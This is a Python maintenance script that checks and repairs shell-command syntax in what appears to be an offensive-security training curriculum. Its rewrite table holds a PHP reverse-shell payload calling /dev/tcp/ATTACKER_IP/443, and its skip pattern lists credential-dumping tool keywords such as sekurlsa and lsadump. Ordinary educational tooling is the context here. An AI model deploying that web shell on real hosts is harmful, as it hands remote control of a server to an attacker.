#!/usr/bin/env python3
"""Make every shell command in the curriculum parse in both bash and zsh.

Two classes of defect, both of which bite when a command is pasted verbatim:

1. `\\'` inside a single-quoted string. Bash does not treat that as an escaped
   quote - the string simply ends - so the command is unbalanced and the rest
   of the line is reinterpreted. Rewritten as a quoted heredoc.

2. Bare `<PLACEHOLDER>` words. `searchsploit <product>` is a redirection, not
   a placeholder, and fails with a confusing syntax error. Quoted so the
   command parses while still reading as something to fill in. `<PORTS>` is
   left alone - the app substitutes it before you ever see it.

Every candidate rewrite is applied only if it actually turns a bash -n AND
zsh -n failure into a pass. Nothing is changed on faith.

Runs over curriculum.json and every pending slice in v4work/slices, so a later
merge of an unconverted section cannot reintroduce a fixed command.
"""
import json, io, os, re, sys, subprocess, glob

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'curriculum.json')
SLICES = (glob.glob(os.path.join(HERE, 'v4work', 'slices', '*.json'))
          # converted outputs too, so a slice fixed after conversion and its
          # output cannot drift apart and block the merge
          + glob.glob(os.path.join(HERE, 'v4work', 'out', '*.json')))

SUB = {'$SUBNET': '10.10.10.0/24', '$DC_IP': '10.10.10.1', '$IP': '10.10.10.5',
       '$HOSTNAME': 'box', '$DC_HOST': 'dc01', '<PORTS>': '22,80',
       'ATTACKER_IP': '10.10.14.2'}

# Windows / msf / prose lines are not bash and must not be "fixed".
WIN = re.compile(
    r'^\s*(reg|powershell|cmd|certutil|copy|type|clip|net |netsh|wmic|dir |schtasks|'
    r'sc |icacls|systeminfo|tasklist|nltest|dsquery|setspn|vssadmin|Get-|Set-|Invoke-|'
    r'New-|Add-|Find-|Import-|\.\\|[A-Za-z]:\\|IEX|\$env:|msiexec|mshta|regsvr32|'
    r'rundll32|bitsadmin|cmdkey|findstr|ipconfig|diskshadow|ntdsutil|dnscmd|gpupdate|'
    r'lsadump|privilege|token|sekurlsa|kerberos|crypto|misc|for /f|echo Set |'
    r'MATCH |SELECT |SET )', re.I)

# Hand-written rewrites for the escaped-quote class.
HEREDOC = {
    'echo \'<?php exec("/bin/bash -c \\\'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1\\\'"); ?>\' '
    '> revshell.php':
        "cat > revshell.php <<'PHP'\n"
        '<?php exec("/bin/bash -c \'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1\'"); ?>\n'
        'PHP',
}

PLACEHOLDER = re.compile(r'(?<![\'"\w>=/-])<([A-Za-z][A-Za-z0-9 ._-]*)>(?![\'"\w])')
# Real markup only. An earlier `<\w+>\s*<` alternative also matched two
# adjacent placeholders such as `<product> <version>`, which are not markup.
MARKUPY = re.compile(r'<\?|<!|<html|<script|</\w', re.I)


def parses(cmd):
    t = cmd
    for k, v in SUB.items():
        t = t.replace(k, v)
    for sh in ('bash', 'zsh'):
        if subprocess.run([sh, '-n'], input=t, capture_output=True,
                          text=True).returncode != 0:
            return False
    return True


def shellish(cmd):
    return bool(re.match(r'^\s*[a-z0-9_./$~-]+(\s|$)', cmd)) and not WIN.match(cmd)


def fix(cmd):
    """Return a repaired command, or None if no safe repair applies."""
    if cmd in HEREDOC:
        return HEREDOC[cmd]
    if MARKUPY.search(cmd):
        return None
    cand = PLACEHOLDER.sub(lambda m: "'<" + m.group(1) + ">'", cmd)
    return cand if cand != cmd else None


def process(path, report):
    data = json.load(io.open(path, encoding='utf-8'))
    changed = 0
    for i in data:
        for c in i.get('commands', []) + (i.get('alternatives') or []):
            cmd = c['cmd']
            if not shellish(cmd) or parses(cmd):
                continue
            cand = fix(cmd)
            if cand and parses(cand):
                report.append((os.path.basename(path), i['id'], cmd[:66], cand[:66]))
                c['cmd'] = cand
                changed += 1
            else:
                report.append((os.path.basename(path), i['id'], cmd[:66], None))
    if changed:
        io.open(path, 'w', encoding='utf-8').write(
            json.dumps(data, indent=1, ensure_ascii=False) + '\n')
    return changed, len(data)


def main():
    report = []
    total = 0
    for p in [SRC] + sorted(SLICES):
        n, _ = process(p, report)
        total += n
        print(f'  {os.path.basename(p):18} fixed {n}')
    fixed = [r for r in report if r[3]]
    unfixed = [r for r in report if not r[3]]
    print(f'\nrepaired {total} command(s)')
    seen = set()
    for f, tid, old, new in fixed:
        if (tid, old) in seen:
            continue
        seen.add((tid, old))
        print(f'  {tid}:\n    - {old}\n    + {new}')
    if unfixed:
        print(f'\nstill not parsing ({len(unfixed)}) - review by hand:')
        for f, tid, old, _ in unfixed:
            print(f'  {tid}: {old}')
    return 0


if __name__ == '__main__':
    sys.exit(main())
